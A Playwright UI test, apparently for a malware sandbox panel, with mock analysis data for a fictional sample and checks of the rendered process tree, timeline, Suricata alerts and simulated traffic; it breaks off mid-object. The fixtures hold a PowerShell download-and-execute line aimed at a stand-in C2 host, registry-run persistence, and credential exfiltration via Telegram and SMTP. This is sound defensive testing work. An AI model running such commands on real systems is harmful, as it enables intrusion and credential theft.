// Artefatos do sandbox (revisao de novembro, 3.7): no painel do ambiente isolado, as miniaturas dos
// prints com a hora, os processos que surgiram desde a primeira listagem (com a linha de comando),
// o aviso quando o agente da VM nao responde e os artefatos depois de o ambiente encerrar. Com o
// Sysmon no template (plano pos-revisao, 5.3): a arvore de processos, as listas, o motivo quando
// ele falta e os dominios e IPs nos IOCs sugeridos do relatorio. Com a captura pelo MikroTik (5.4):
// o pcap para baixar, o que o Suricata achou e o motivo quando a captura falha.
import { chromium } from 'playwright';

import { ATTACK, createState, entries, ORIGIN, OUT, runningSandbox, setupMock, watchErrors } from './mock-api.mjs';

const browser = await chromium.launch();
const context = await browser.newContext({ viewport: { width: 1440, height: 900 } });
const state = createState({ loggedIn: true });
const t = (min) => new Date(Date.UTC(2026, 10, 12, 15, min)).toISOString();
const shots = Array.from({ length: 12 }, (_, i) => ({ id: `s${i}`, createdAt: t(i) }));
const proc = (pid, ppid, name, cmd) => ({ pid, ppid, name, cmd });
const appeared = [proc(4410, 3020, 'fatura.exe', '"D:\\fatura.exe" /silent'), proc(4512, 4410, 'powershell.exe', 'powershell -enc SQBFAFgA')];
const sp = (time, pid, ppid, image, cmd, parentImage) => ({ time: t(time), pid, ppid, image, cmd, parentImage, user: null, hashes: null });
const sysmon = {
  at: t(11),
  available: true,
  events: 6,
  truncated: false,
  processes: [
    sp(1, 4410, 3020, 'D:\\fatura.exe', '"D:\\fatura.exe" /silent', 'C:\\Windows\\explorer.exe'),
    sp(2, 4512, 4410, 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'powershell -enc SQBFAFgA', 'D:\\fatura.exe'),
  ],
  network: [{ time: t(3), image: 'powershell.exe', protocol: 'tcp', dstIp: '203.0.113.7', dstPort: 443, dstHost: null }],
  dns: [{ time: t(3), image: 'powershell.exe', query: 'c2.evil.example', results: '203.0.113.7;' }],
  files: [{ time: t(4), image: 'powershell.exe', path: 'C:\\Users\\Public\\stage2.dll' }],
  registry: [{ time: t(5), image: 'powershell.exe', action: 'SetValue', key: 'HKU\\S-1-5-21\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\upd', details: 'C:\\Users\\Public\\stage2.dll' }],
};
const network = {
  status: 'STORED',
  error: null,
  mac: 'BC:24:11:00:23:8D',
  packets: 1532,
  bytes: 2_400_000,
  truncated: false,
  startedAt: t(0),
  stoppedAt: t(11),
  pcap: true,
  ids: {
    status: 'DONE',
    error: null,
    ms: 26000,
    finishedAt: t(12),
    result: {
      alertsTotal: 3,
      version: '7.0.10 RELEASE',
      rules: { count: 53477, updatedAt: t(0) },
      alerts: [
        { sid: 2027865, signature: 'ET MALWARE Possible Cobalt Strike Beacon', severity: 1, proto: 'TCP', src: '10.10.0.2:49711', dst: '203.0.113.7:443', count: 2, by: [{ image: 'powershell.exe', sample: true }] },
        { sid: 2013028, signature: 'ET POLICY curl User-Agent Outbound', severity: 3, proto: 'TCP', src: '10.10.0.2:49712', dst: '198.51.100.4:80', count: 1 },
      ],
      dns: [{ name: 'c2.evil.example', type: 'A', answers: ['203.0.113.7'], count: 4 }],
      http: [{ host: 'evil.example', method: 'GET', url: '/stage2.bin', status: 200, dst: '198.51.100.4:80', count: 1 }],
      flows: [{ proto: 'TCP', app: 'tls', dst: '203.0.113.7:443', sent: 5242880, received: 900, count: 3, by: [{ image: 'powershell.exe', sample: true }] }],
      files: [
        { name: '/stage2.bin', size: 73802, sha256: 'ab'.repeat(32), complete: true, host: 'evil.example', src: '198.51.100.4:80', dst: '10.10.0.2:49712', count: 1, by: [{ image: 'powershell.exe', sample: true }] },
        { name: '/grande.iso', size: 90000000, sha256: null, complete: false, host: null, src: '198.51.100.4:80', dst: '10.10.0.2:49713', count: 1, by: [] },
      ],
      tls: [{ sni: 'c2.evil.example', issuer: 'CN=Fake CA', ja3: '284deaeae14ea5ddc96c5d7e59855422', dst: '203.0.113.7:443', count: 3 }],
    },
  },
};
state.sandboxes.e1 = runningSandbox('e1', 40);
state.sandboxArtifacts = {
  'sb-e1': { status: 'RUNNING', note: null, intervalS: 60, screenshots: shots, processes: { at: t(11), firstAt: t(0), lists: 12, current: [], appeared }, sysmon, captureEnabled: true, network, interaction: { clicks: [{ time: t(3), app: 'setup', window: 'Setup', button: 'Avançar' }] }, reboot: { status: 'DONE', at: t(5), dueAt: null } },
  'sb-e4': { status: 'RUNNING', note: 'o qemu-guest-agent não respondeu na VM (instalado e rodando no template?)', intervalS: 60, screenshots: shots.slice(0, 2), processes: null, sysmon: null, captureEnabled: true, network: { status: 'FAILED', error: 'sniffer do MikroTik: o RouterOS recusou o usuário ou a senha', mac: 'BC:24:11:00:23:8E', packets: null, bytes: null, truncated: false, startedAt: t(0), stoppedAt: t(0), pcap: false, ids: null } },
  'sb-e3': { status: 'RUNNING', note: null, intervalS: 60, screenshots: [], processes: { at: t(1), firstAt: t(0), lists: 2, current: [], appeared: [] }, sysmon: { at: t(1), available: false, reason: 'Sysmon não instalado no template (canal Microsoft-Windows-Sysmon/Operational ausente)' } },
};
// Linha do tempo (plans/sandbox-execucoes, fase 3): a amostra, o PowerShell que ela abriu e o ruido
// do Windows (um svchost), com as marcas do ambiente.
const at = (min, sec) => new Date(Date.UTC(2026, 10, 12, 15, min, sec)).toISOString();
const ev = (min, sec, kind, image, pid, sample, detail) => ({ time: at(min, sec), kind, image, pid, sample, detail });
ATTACK.tactics.splice(2, 0, { id: 'persistence', name: 'Persistence' }, { id: 'command-and-control', name: 'Command and Control' });
ATTACK.techniques.push(
  { id: 'T1105', name: 'Ingress Tool Transfer', tactics: ['command-and-control'] },
  { id: 'T1547.001', name: 'Registry Run Keys / Startup Folder', tactics: ['persistence'] },
);
const apiCall = (id, category, api, args, extra = {}) => ({
  id, category, api, args, time: new Date(Date.UTC(2026, 10, 13, 12, 0, 4)).toISOString(), pid: 4410, image: 'D:\\fatura.exe', result: '0', fromMemory: false, count: 1, ...extra,
});
state.sandboxApiCalls = {
  'sb-e1': {
    enabled: true,
    counts: { crypto: 1, mutex: 1, input: 1 },
    fromMemory: 1,
    mutexes: ['Global\\DaMemoria'],
    calls: [
      apiCall('c1', 'crypto', 'BCryptEncrypt', [{ size: 32, text: 'senha=<b>x</b>' }]),
      apiCall('c2', 'mutex', 'CreateMutexA', ['Global\\DaMemoria'], { fromMemory: true }),
      apiCall('c3', 'input', 'GetAsyncKeyState', [13], { count: 1700 }),
    ],
  },
};
state.sandboxScripts = {
  'sb-e1': {
    enabled: true,
    error: null,
    scripts: [
      {
        id: 'sc1', source: 'powershell', time: new Date(Date.UTC(2026, 10, 13, 12, 0, 5)).toISOString(), pid: 4512, image: 'C:\\Windows\\powershell.exe', sample: true, app: 'PowerShell', name: null,
        sha256: 'ef'.repeat(32), size: 90, truncated: false, text: 'IEX (New-Object Net.WebClient).DownloadString("http://c2.example/<img src=x>")', cut: false, childEntryId: null,
        analysis: { language: 'powershell', risk: 'high', urls: ['http://c2.example/a'], findings: [{ name: 'DownloadString', why: 'baixa conteúdo da internet', kind: 'download', layer: 0 }] },
      },
      {
        id: 'sc2', source: 'amsi', time: new Date(Date.UTC(2026, 10, 13, 12, 0, 6)).toISOString(), pid: 4512, image: 'C:\\Windows\\powershell.exe', sample: true, app: 'DotNet', name: 'Stage2',
        sha256: '0a'.repeat(32), size: 4096, truncated: false, text: null, cut: false, childEntryId: 'e2', analysis: null,
      },
      {
        id: 'sc3', source: 'powershell', time: new Date(Date.UTC(2026, 10, 13, 12, 0, 7)).toISOString(), pid: 9, image: null, sample: false, app: 'PowerShell', name: null,
        sha256: '0b'.repeat(32), size: 10, truncated: false, text: 'Get-Date', cut: false, childEntryId: null, analysis: null,
      },
    ],
  },
};
const trafficEvent = (seq, kind, extra) => ({
  seq, kind, time: new Date(Date.UTC(2026, 10, 13, 12, 0, seq)).toISOString(), proto: 'tcp', dst: '198.18.0.12', dstPort: 443, host: 'api.telegram.org', tls: true, simulated: true, by: [], ...extra,
});
state.sandboxTraffic = {
  'sb-e1': {
    mode: 'fake',
    tlsInspect: true,
    ca: { at: null, error: null },
    keys: true,
    counts: { dns: 1, http: 1, mail: 1 },
    events: [
      trafficEvent(1, 'dns', { proto: 'udp', dst: '192.168.1.1', dstPort: 53, tls: false, qtype: 'A', answers: ['198.18.0.12'] }),
      trafficEvent(2, 'http', {
        method: 'POST', url: 'https://api.telegram.org/bot1:A/sendMessage', status: 200, headers: { 'User-Agent': 'python-requests/2.31' },
        by: [{ image: 'powershell.exe', sample: true }], request: { size: 26, sha256: 'ab'.repeat(32), text: '{"text":"<b>senha</b>=123"}' },
      }),
      trafficEvent(3, 'mail', { host: 'mail.vitima.com', dstPort: 587, user: 'logs@vitima.com', password: 's3nh@', from: 'logs@vitima.com', to: ['ladrao@evil.example'], request: { size: 4, hex: '00ff4d5a' } }),
    ],
  },
};
state.sandboxDropped = {
  'sb-e1': {
    enabled: true,
    busy: false,
    scheduledAt: null,
    files: [
      { id: 'd1', path: 'C:\\Users\\Public\\stage2.dll', image: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', size: 73802, sha256: 'cd'.repeat(32), childEntryId: 'e2', error: null },
      { id: 'd2', path: 'C:\\Users\\Public\\sumiu.exe', image: null, size: null, sha256: null, childEntryId: null, error: 'o arquivo não existe mais na VM' },
    ],
  },
};
state.sandboxBehaviors = {
  'sb-e1': {
    sample: { name: 'fatura.exe', found: true },
    behaviors: [
      { id: 'autorun', level: 'high', techniques: ['T1547.001'], count: 1, evidence: [{ time: at(5, 0), image: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', pid: 4512, text: 'HKU\\S-1-5-21\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\upd = C:\\Users\\Public\\stage2.dll' }] },
      { id: 'dropExecutable', level: 'medium', techniques: ['T1105'], count: 1, evidence: [{ time: at(4, 0), image: null, pid: null, text: 'C:\\Users\\Public\\stage2.dll' }] },
    ],
    attack: [
      { id: 'T1105', behaviors: ['dropExecutable'], sigma: [] },
      { id: 'T1547.001', behaviors: ['autorun'], sigma: ['CurrentVersion Autorun Keys'] },
    ],
  },
};
state.sandboxTimelines = {
  'sb-e1': {
    sample: {
      name: 'fatura.exe',
      found: true,
      processes: 2,
      linked: [{ image: 'C:\\Windows\\explorer.exe', pid: 3020, via: 'injection', by: 'D:\\fatura.exe', time: at(1, 40) }],
    },
    events: [
      ev(1, 0, 'process', 'D:\\fatura.exe', 4410, true, { cmd: '"D:\\fatura.exe" /silent', parentImage: 'C:\\Windows\\explorer.exe', ppid: 3020, user: null }),
      ev(1, 30, 'process', 'C:\\Windows\\System32\\svchost.exe', 900, false, { cmd: 'svchost.exe -k netsvcs', parentImage: null, ppid: 600, user: null }),
      ev(2, 0, 'process', 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 4512, true, { cmd: 'powershell -enc SQBFAFgA', parentImage: 'D:\\fatura.exe', ppid: 4410, user: null }),
      ev(3, 0, 'dns', 'powershell.exe', null, true, { query: 'c2.evil.example', results: '203.0.113.7;' }),
      ev(3, 5, 'network', 'powershell.exe', null, true, { protocol: 'tcp', host: null, ip: '203.0.113.7', port: 443 }),
      ev(3, 20, 'dns', 'svchost.exe', null, false, { query: 'settings-win.data.microsoft.com', results: null }),
      ev(4, 0, 'file', 'powershell.exe', null, true, { path: 'C:\\Users\\Public\\stage2.dll' }),
      ev(5, 0, 'registry', 'powershell.exe', null, true, { action: 'SetValue', key: 'HKU\\S-1-5-21\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\upd', details: 'C:\\Users\\Public\\stage2.dll' }),
    ],
    markers: [
      { kind: 'started', time: at(0, 0) },
      { kind: 'autorun', time: at(0, 55) },
      { kind: 'sample', time: at(1, 0) },
      { kind: 'screenshot', time: at(2, 30), id: 's2' },
    ],
  },
};
const procNode = (guid, parent, pid, image, cmd, extra = {}) => ({
  guid, parent, pid, image, cmd, user: 'FIN-042\\ana', integrity: 'High', cwd: 'C:\\Users\\ana\\Downloads\\', sha256: 'ab'.repeat(32), description: 'Fatura', company: 'Acme', version: '1.0', originalName: null, openedBy: { image: 'C:\\Windows\\explorer.exe', pid: 4328 }, time: at(1, 0), via: parent ? 'child' : 'sample', by: null, counts: {}, apiCalls: 0, behaviors: [], sigma: [], ...extra,
});
state.sandboxProcesses = {
  'sb-e1': {
    sample: { name: 'fatura.exe', found: true },
    total: 3,
    nodes: [
      procNode('{g1}', null, 4410, 'D:\\fatura.exe', '"D:\\fatura.exe" /silent', { counts: { module: 2 }, apiCalls: 3 }),
      procNode('{g2}', '{g1}', 4512, 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'powershell -enc <b>SQBFAFgA</b>', { counts: { dns: 1, network: 1, file: 1, registry: 1 }, behaviors: [{ id: 'autorun', level: 'high' }], sigma: [{ title: 'Suspicious Encoded PowerShell', level: 'high' }] }),
      procNode('{g3}', null, 3020, 'C:\\Windows\\explorer.exe', null, { via: 'injection', by: 'D:\\fatura.exe' }),
    ],
  },
};
for (const e of state.sandboxTimelines['sb-e1'].events) {
  if (e.image.endsWith('powershell.exe') && e.kind !== 'process') e.guid = '{g2}';
}
state.sandboxTimelines['sb-e1'].events.push({
  ...ev(1, 1, 'module', 'D:\\fatura.exe', 4410, false, { path: 'C:\\Users\\Public\\evil.dll', signature: null, signed: 0 }),
  guid: '{g1}',
});
state.sandboxRecordings = { 'sb-e1': [at(0, 10), at(1, 0), at(1, 2), at(9, 0)] };
state.sysmonIndicators = { e1: ['c2.evil.example', '203.0.113.7'] };
state.networkIndicators = { e1: ['c2.evil.example', 'evil.example'] };
await setupMock(context, state);
const page = await context.newPage();
watchErrors(page);
const settle = (ms = 500) => page.waitForTimeout(ms);

let failures = 0;
const expect = (label, ok, detail = '') => {
  if (!ok) failures += 1;
  console.log(`${ok ? 'ok  ' : 'FALHA'} ${label}${detail ? ` (${detail})` : ''}`);
};
const block = page.locator('.dl-sandbox-artifacts');

// 1. Em execucao: miniaturas e processos novos.
await page.goto(ORIGIN + '/entries/e1?tab=analise', { waitUntil: 'networkidle' });
await block.waitFor();
const thumbs = block.locator('.dl-sandbox-artifacts__shots li');
expect('8 miniaturas: o primeiro print e os 7 mais recentes', (await thumbs.count()) === 8);
const links = await thumbs.locator('a').evaluateAll((as) => as.map((a) => a.getAttribute('href')));
expect('a primeira é o primeiro print, a última o mais recente', links[0].endsWith('/s0') && links[7].endsWith('/s11'), links.join(' '));
expect('a imagem carrega', await thumbs.first().locator('img').evaluate((img) => img.complete && img.naturalWidth > 0));
expect('aviso de quantos foram guardados', (await block.innerText()).includes('12 prints guardados'));
const summary = await block.locator('.dl-sandbox-artifacts__summary:not(.dl-sysmon__summary):not(.dl-network__summary)').innerText();
expect('resumo dos processos novos', summary.startsWith('2 processo(s) surgiram desde a primeira listagem'), summary);
const rows = (await block.locator('table[aria-label="Processos que surgiram"] tbody tr').allInnerTexts()).map((r) => r.replace(/\s+/g, ' ').trim());
expect('processo com o pai e a linha de comando', rows[1] === '4512 4410 powershell.exe powershell -enc SQBFAFgA', rows.join(' || '));
expect('aviso de que o guest pode esconder processos', (await block.innerText()).includes('um malware pode esconder processos'));
// 1b. Sysmon: arvore (o PowerShell sob a amostra, que esta sob o explorer) e as listas.
const tree = block.locator('ul[aria-label="Árvore de processos do Sysmon"]');
const root = (await tree.locator(':scope > li > .dl-sysmon__proc').innerText()).replace(/\s+/g, ' ');
expect('raiz da árvore: explorer → fatura.exe', root.startsWith('explorer.exe → fatura.exe PID 4410'), root);
const child = (await tree.locator(':scope > li > ul > li > .dl-sysmon__proc').innerText()).replace(/\s+/g, ' ');
expect('o PowerShell é filho da amostra', child === 'powershell.exe PID 4512', child);
const tableText = async (label) => (await block.locator(`table[aria-label="${label}"] tbody`).innerText()).replace(/\s+/g, ' ');
expect('conexão com destino e porta', (await tableText('Conexões de rede')).includes('203.0.113.7:443'));
expect('consulta DNS com a resposta', (await tableText('Consultas DNS')).includes('c2.evil.example → 203.0.113.7'));
expect('arquivo criado', (await tableText('Arquivos criados')).includes('C:\\Users\\Public\\stage2.dll'));
expect('chave de inicialização', (await tableText('Registro alterado')).includes('CurrentVersion\\Run\\upd = C:'));
// 1f. Linha do tempo da execucao (fase 3): por padrao so a amostra, com as marcas do ambiente.
const behavior = block.locator('details.dl-behavior');
await behavior.locator('tbody details summary').first().click();
expect(
  'o que a amostra fez: a frase, a prova ao abrir e a mais grave primeiro',
  (await behavior.locator('tbody tr').count()) === 2 &&
    (await behavior.locator('tbody tr').first().innerText()).includes('Passa a iniciar junto com o Windows') &&
    (await behavior.locator('tbody tr code').first().isVisible()),
  await behavior.innerText(),
);
expect(
  'matriz do ATT&CK: as técnicas por tática, com a origem',
  (await behavior.locator('.dl-behavior__matrix > div').allInnerTexts()).join('|').replace(/\s+/g, ' ') ===
    'Persistence T1547.001 Registry Run Keys / Startup Folder Passa a iniciar junto com o Windows; Sigma: CurrentVersion Autorun Keys|Command and Control T1105 Ingress Tool Transfer Grava programas ou scripts no disco',
  await behavior.locator('.dl-behavior__matrix').innerText(),
);
await behavior.screenshot({ path: `${OUT}/sandbox-comportamento.png` });
const scripts = block.locator('details.dl-scripts');
const lines = scripts.locator('.dl-traffic__list > li');
expect('scripts: de início, só os da amostra', (await lines.count()) === 2);
await lines.nth(0).locator('summary').click();
const scriptText = (await lines.nth(0).innerText()).replace(/\s+/g, ' ');
expect(
  'script: risco, achado e texto, sem virar HTML',
  scriptText.includes('Risco alto') && scriptText.includes('baixa conteúdo da internet') && scriptText.includes('<img src=x>') && (await lines.nth(0).locator('img').count()) === 0,
  scriptText,
);
await lines.nth(1).locator('summary').click();
expect('assembly .NET: a amostra filha', (await lines.nth(1).locator('a[href="/entries/e2"]').count()) === 1);
await scripts.screenshot({ path: `${OUT}/sandbox-scripts.png` });
await scripts.locator('button', { hasText: 'Mostrar também os do Windows (1)' }).click();
expect('os do Windows, a pedido', (await lines.count()) === 3);
// Arvore de processos: hierarquia, o pior achado e a ficha do processo.
const treeBlock = block.locator('.dl-proctree');
const treeNode = (name) => treeBlock.locator('.dl-proctree__node', { hasText: name });
expect('árvore: o filho dentro do pai', (await treeBlock.locator('li > ul .dl-proctree__node').count()) === 1 && (await treeBlock.locator('li > ul').innerText()).includes('PID 4512'));
expect('árvore: injetado com o motivo', (await treeNode('explorer.exe').innerText()).includes('recebeu código injetado'));
await treeNode('powershell.exe').click();
const card = treeBlock.locator('.dl-proctree__details');
await card.locator('.dl-proctree__events li').first().waitFor();
const cardText = await card.innerText();
expect('ficha: usuário, achados e só os eventos dele, sem HTML', cardText.includes('FIN-042\\ana') && cardText.includes('Suspicious Encoded PowerShell') && cardText.includes('stage2.dll') && (await card.locator('.dl-proctree__events li').count()) === 4 && (await treeBlock.locator('b').count()) === 0, cardText.slice(0, 200));
await treeBlock.screenshot({ path: `${OUT}/sandbox-arvore.png` });
await card.locator('button', { hasText: 'DNS (1)' }).click();
await page.waitForFunction(() => document.querySelectorAll('.dl-proctree__events li').length === 1);
await treeNode('fatura.exe').first().click();
await page.waitForFunction(() => document.querySelector('.dl-proctree__events')?.textContent.includes('evil.dll'));
expect('módulo sem assinatura', (await card.innerText()).includes('sem assinatura válida'));
expect('relatório em JSON', (await block.locator('a[href="/api/sandbox/sb-e1/report"]').count()) === 1);
// Arquivo mandado para a VM no ar.
await page.locator('.hpsm-section input[type="file"][aria-label="Enviar arquivo à VM"]').setInputFiles({ name: 'senha.txt', mimeType: 'text/plain', buffer: Buffer.from('1234') });
await page.getByText('Arquivo na VM:').waitFor();
expect('arquivo enviado à VM', state.sandboxFiles?.[0] === 'senha.txt');
const apiBlock = block.locator('details.dl-api-calls');
const apiRows = apiBlock.locator('tbody tr');
const firstCall = (await apiRows.nth(0).innerText()).replace(/\s+/g, ' ');
expect('chamadas de API: o texto antes de cifrar, sem virar HTML', firstCall.includes('BCryptEncrypt') && firstCall.includes('"senha=<b>x</b>" (32 bytes)') && (await apiRows.locator('b').count()) === 0, firstCall);
expect('mutex em destaque e contagem', (await apiBlock.innerText()).includes('Global\\DaMemoria') && (await apiRows.nth(2).innerText()).includes('1.700'));
await apiBlock.screenshot({ path: `${OUT}/sandbox-api.png` });
await apiBlock.locator('button', { hasText: 'da memória (1)' }).click();
await page.waitForFunction(() => document.querySelectorAll('.dl-api-calls tbody tr').length === 1);
expect('filtro do código em memória', (await apiRows.first().innerText()).includes('CreateMutexA'));
const clicks = block.locator('table[aria-label="Cliques do usuário simulado"]');
expect('cliques do usuário simulado e o reinício', (await clicks.innerText()).includes('Avançar') && (await block.innerText()).includes('VM reiniciada às'));
const traffic = block.locator('details.dl-traffic:not(.dl-scripts):not(.dl-api-calls)').first();
const talks = traffic.locator('.dl-traffic__list > li');
expect('conversas: o modo e as três linhas', (await traffic.innerText()).includes('Internet simulada') && (await talks.count()) === 3);
await talks.nth(1).locator('summary').click();
const httpRow = (await talks.nth(1).innerText()).replace(/\s+/g, ' ');
expect(
  'HTTPS aberto: endereço, processo da amostra e corpo como texto, sem virar HTML',
  httpRow.includes('POST https://api.telegram.org/bot1:A/sendMessage → 200') && httpRow.includes('powershell.exe') && httpRow.includes('<b>senha</b>') && (await talks.nth(1).locator('b').count()) === 0,
  httpRow,
);
await talks.nth(2).locator('summary').click();
const mailRow = (await talks.nth(2).innerText()).replace(/\s+/g, ' ');
expect('e-mail: conta, senha e corpo binário em hexadecimal', mailRow.includes('s3nh@') && mailRow.includes('ladrao@evil.example') && mailRow.includes('00 ff 4d 5a'), mailRow);
expect('chaves do TLS para baixar', (await traffic.locator('a[href="/api/sandbox/sb-e1/network/keys"]').count()) === 1);
await traffic.screenshot({ path: `${OUT}/sandbox-trafego.png` });
await traffic.locator('.dl-traffic__kinds button', { hasText: 'E-mail' }).click();
await page.waitForFunction(() => document.querySelectorAll('.dl-traffic:not(.dl-scripts) .dl-traffic__list > li').length === 1);
expect('filtro por tipo', (await talks.first().innerText()).includes('mail.vitima.com'));
const dropped = block.locator('details.dl-dropped');
const droppedText = (await dropped.innerText()).replace(/\s+/g, ' ');
expect(
  'arquivos gravados: a amostra filha, ou o motivo',
  (await dropped.locator('a[href="/entries/e2"]').count()) === 1 && droppedText.includes('stage2.dll') && droppedText.includes('o arquivo não existe mais na VM'),
  droppedText,
);
await dropped.locator('button', { hasText: 'Recuperar arquivos agora' }).click();
await page.waitForTimeout(200);
expect('recuperar agora pede à API', state.droppedRequests?.join() === 'sb-e1');
await dropped.screenshot({ path: `${OUT}/sandbox-arquivos.png` });
const timeline = block.locator('details.dl-timeline');
expect('linha do tempo recolhida, sem pedir nada antes de abrir', !(await timeline.evaluate((d) => d.open)) && !(state.timelineQueries ?? []).length);
await timeline.locator('summary').click();
const tlItems = timeline.locator('.dl-timeline__list > li');
await tlItems.first().waitFor();
const tlRows = async () => (await tlItems.allInnerTexts()).map((r) => r.replace(/\s+/g, ' ').trim());
let tl = await tlRows();
expect(
  'só a amostra por padrão: 6 eventos e as 4 marcas intercaladas, sem o svchost',
  (await timeline.getByLabel('Só a amostra e o que ela abriu ou injetou').isChecked()) &&
    tl.length === 10 &&
    tl[0].endsWith('Ambiente no ar') &&
    tl[1].endsWith('Amostra aberta pela execução automática') &&
    !tl.some((r) => r.includes('svchost')),
  tl.join(' || '),
);
expect(
  'evento com tipo, processo e detalhe; print como link',
  tl.some((r) => r.includes('DNS powershell.exe c2.evil.example → 203.0.113.7')) &&
    tl.some((r) => r.includes('rede powershell.exe tcp 203.0.113.7:443')) &&
    (await timeline.locator('.dl-timeline__marker a').getAttribute('href')) === '/api/sandbox/sb-e1/artifacts/s2',
  tl.join(' || '),
);
await timeline.getByLabel('Tudo (com o ruído do sistema)').check();
await page.waitForFunction(() => document.querySelectorAll('details.dl-timeline .dl-timeline__list > li').length === 12);
tl = await tlRows();
const noiseRow = tl.find((r) => r.includes('svchost.exe -k netsvcs')) ?? '';
expect(
  'tudo: o ruído do Windows junto; a amostra marcada em texto, não só em cor',
  noiseRow && !noiseRow.includes('amostra') && (await timeline.locator('.dl-timeline__event.is-sample .dl-timeline__tag').count()) === 6 && state.timelineQueries.at(-1).includes('scope=all'),
  tl.join(' || '),
);
await timeline.getByLabel('processo').uncheck({ force: true });
await page.waitForFunction(() => document.querySelectorAll('details.dl-timeline .dl-timeline__list > li').length === 9);
expect('filtro por tipo vai ao servidor', state.timelineQueries.at(-1).includes('kinds=injection%2Cnetwork%2Cdns%2Cfile%2Cregistry'), state.timelineQueries.at(-1));
// Exportacao (plans/ajustes-usabilidade, item 6): os filtros da tela, sem a pagina.
const exportLinks = await timeline.locator('.dl-timeline__head a').evaluateAll((as) => as.map((a) => `${a.textContent}=${a.getAttribute('href')}`));
expect(
  'exportar CSV e JSON com o escopo e os tipos da tela',
  exportLinks.join(' | ') ===
    'Exportar CSV=/api/sandbox/sb-e1/timeline/export?scope=all&kinds=injection%2Cnetwork%2Cdns%2Cfile%2Cregistry&format=csv | Exportar JSON=/api/sandbox/sb-e1/timeline/export?scope=all&kinds=injection%2Cnetwork%2Cdns%2Cfile%2Cregistry&format=json',
  exportLinks.join(' | '),
);
await timeline.screenshot({ path: `${OUT}/sandbox-linha-do-tempo.png` });
await timeline.getByLabel('processo').check({ force: true });

// 1e. Trafego de rede (5.4): o pcap e o Suricata.
const net = block.locator('.dl-network');
const netSummary = (await net.locator('.dl-network__summary').allInnerTexts()).join(' | ');
expect('pcap: pacotes e tamanho', netSummary.includes('1532 pacote(s), 2,3 MB'), netSummary);
expect('link de download do pcap', (await net.locator('a[download]').getAttribute('href')) === '/api/sandbox/sb-e1/pcap');
expect('resumo do Suricata com as regras', netSummary.includes('Suricata: 3 alerta(s).') && netSummary.includes('Regras ET Open: 53477'), netSummary);
const alertRows = (await net.locator('table[aria-label="Alertas do Suricata"] tbody tr').allInnerTexts()).map((r) => r.replace(/\s+/g, ' ').trim());
expect('alerta de severidade alta primeiro, com o fluxo', alertRows[0]?.startsWith('alta ET MALWARE Possible Cobalt Strike Beacon powershell.exe (amostra) TCP 10.10.0.2:49711 → 203.0.113.7:443 2'), alertRows.join(' || '));
const netTable = async (label) => (await net.locator(`table[aria-label="${label}"] tbody`).innerText()).replace(/\s+/g, ' ');
expect('DNS com a resposta', (await netTable('Consultas DNS no tráfego')).includes('c2.evil.example — A 4 203.0.113.7'));
expect('HTTP com host e caminho', (await netTable('Pedidos HTTP')).includes('evil.example/stage2.bin'));
const flowTable = await netTable('Conexões por destino');
expect('bytes por destino, com o processo da amostra', flowTable.includes('powershell.exe (amostra) TCP · tls 3 5 MB 900 B 203.0.113.7:443'), flowTable);
const fileTable = await netTable('Arquivos transferidos');
expect('arquivo inteiro com SHA-256; o cortado sem hash', fileTable.includes(`evil.example (198.51.100.4:80) ${'ab'.repeat(32)}`) && fileTable.includes('chegou incompleto'), fileTable);
expect('TLS com o SNI e o emissor', (await netTable('Conexões TLS')).includes('CN=Fake CA c2.evil.example'));
await block.scrollIntoViewIfNeeded();
await page.screenshot({ path: `${OUT}/sandbox-artefatos.png`, fullPage: true });

// 1c. O dominio e o IP vao para os IOCs sugeridos do relatorio.
await page.goto(ORIGIN + '/entries/e1?tab=relatorios', { waitUntil: 'networkidle' });
await page.locator('button:has-text("Inserir IOCs sugeridos")').click();
await settle(200);
const iocs = await page.inputValue('#report-iocs');
expect('IOCs sugeridos com o que o Sysmon viu', iocs.includes('c2.evil.example') && iocs.includes('203.0.113.7'), iocs);
expect('IOCs sugeridos com o host do tráfego (Suricata)', iocs.split('\n').includes('evil.example'), iocs);

// 1d. Windows sem Sysmon no template: o motivo, e os processos de sempre.
state.sandboxes.e3 = runningSandbox('e3', 40);
await page.goto(ORIGIN + '/entries/e3?tab=analise', { waitUntil: 'networkidle' });
await block.waitFor();
expect('sem Sysmon: o motivo na tela', (await block.innerText()).includes('Sysmon: Sysmon não instalado no template'));

// 2. Agente que nao responde: o motivo, e os prints continuam.
state.sandboxes.e4 = runningSandbox('e4', 40);
await page.goto(ORIGIN + '/entries/e4?tab=analise', { waitUntil: 'networkidle' });
await block.waitFor();
expect('motivo do agente', (await page.locator('.hpsm-msg--warning .hpsm-msg__text').allInnerTexts()).join(' ').includes('qemu-guest-agent não respondeu'));
expect('prints mesmo sem o agente', (await block.locator('.dl-sandbox-artifacts__shots li').count()) === 2);
expect('captura de rede com falha: o motivo', (await page.locator('.hpsm-msg--warning .hpsm-msg__text').allInnerTexts()).join(' ').includes('A captura de rede não funcionou: sniffer do MikroTik: o RouterOS recusou'));

// 3. Encerrado: os artefatos ficam.
state.sandboxes.e1 = { ...runningSandbox('e1', 40), status: 'STOPPED' };
await page.goto(ORIGIN + '/entries/e1?tab=analise', { waitUntil: 'networkidle' });
await block.waitFor();
expect('encerrado: artefatos continuam visíveis', (await block.locator('.dl-sandbox-artifacts__shots li').count()) === 8);

const rec = page.locator('.dl-recording');
await rec.locator('summary').click();
await rec.locator('input[type="range"]').fill('2');
expect('gravação: a posição escolhe o quadro', (await rec.locator('img').getAttribute('src')).endsWith('/recording/2'));
await rec.locator('button').click();
await page.waitForFunction(() => document.querySelector('.dl-recording img')?.src.endsWith('/recording/3'));
expect('gravação: chega ao fim e para', (await rec.locator('button').innerText()) === 'Reproduzir');

// 3b. Historico de execucoes (fase 1): a anterior fica recolhida e so carrega ao abrir.
state.sandboxRuns = {
  e1: [
    { id: 'sb-e1', status: 'STOPPED', createdAt: t(0), startedAt: t(0), stoppedAt: t(11), autoRun: 'DONE', autoRunAt: t(1), autoRunUser: 'SANDBOX\\analista', autoRunSysmon: true, autoRunError: null, analyst: { id: 'u1', displayName: 'Ana Souza' } },
